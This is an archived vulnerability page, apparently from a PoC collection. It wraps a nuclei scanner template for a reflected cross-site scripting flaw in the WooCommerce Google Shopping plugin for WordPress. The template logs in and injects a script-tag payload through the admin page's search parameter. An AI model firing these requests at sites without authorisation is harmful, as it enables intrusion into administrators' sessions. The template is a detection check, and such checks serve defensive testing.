---
title: 'elex-woocommerce-xss: WordPress WooCommerce Google Shopping < 1.2.4 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WooCommerce Google Shopping
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/elex-woocommerce-xss.yaml
biupoc_url: https://poc.biu.life/ti/af_WAuG_LGun1dpo-8yLZrLJg0xKKUHC1J2_BGXiwfnI0f8iwDq21HDJTU21vieD02kznG1GNQd4saj3SN2fFDG30FlQA9hHIrAZouZfTO-dqsRKe6x6oWyriWLO-3w4X2J9Q1YSCdU-
references:
- https://wpscan.com/plugin/elex-woocommerce-google-product-feed-plugin-basic/
- https://solidwp.com/blog/wordpress-vulnerability-report-september-2021-part-3/
- https://wpscan.com/vulnerability/ee99521d-be25-41ef-8988-5cfd66e9c5ca/
---

# elex-woocommerce-xss: WordPress WooCommerce Google Shopping < 1.2.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/af_WAuG_LGun1dpo-8yLZrLJg0xKKUHC1J2_BGXiwfnI0f8iwDq21HDJTU21vieD02kznG1GNQd4saj3SN2fFDG30FlQA9hHIrAZouZfTO-dqsRKe6x6oWyriWLO-3w4X2J9Q1YSCdU-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WooCommerce Google Shopping
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress WooCommerce Google Shopping < 1.2.4 is susceptible to cross-site scripting because the plugin does not sanitize or escape the search GET parameter before outputting it back in the page and executing it in a logged in admin context.

## PoC

```yaml
id: elex-woocommerce-xss

info:
  name: WordPress WooCommerce Google Shopping < 1.2.4 - Cross-Site Scripting
  author: dhiyaneshDk
  severity: high
  description: WordPress WooCommerce Google Shopping < 1.2.4 is susceptible to cross-site scripting because the plugin does not sanitize or escape the search GET parameter before outputting it back in the page and executing it in a logged in admin context.
  reference:
    - https://wpscan.com/vulnerability/647448d6-32c0-4b38-a40a-3b54c55f4e2e
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: wp-plugin,xss,authenticated,woocommerce,wpscan,wordpress,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=elex-product-feed-manage&search=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "</script><script>alert(document.domain)</script>"

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100af9f7aa47d596f256448996604d1ac080bd213ee4deea37a5493cdf0e877faa6022100a2c728038d4eb865ca5c8a02a592b95a05f0c5ca93433c305796effa25ec4b56:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_elex-woocommerce-xss-wordpress-woocommerce-google-shopping-1-2-4-cross-site-scripting.yaml`](../../pocs/2025/2025_elex-woocommerce-xss-wordpress-woocommerce-google-shopping-1-2-4-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/elex-woocommerce-xss.yaml
- https://wpscan.com/plugin/elex-woocommerce-google-product-feed-plugin-basic/
- https://solidwp.com/blog/wordpress-vulnerability-report-september-2021-part-3/
- https://wpscan.com/vulnerability/ee99521d-be25-41ef-8988-5cfd66e9c5ca/
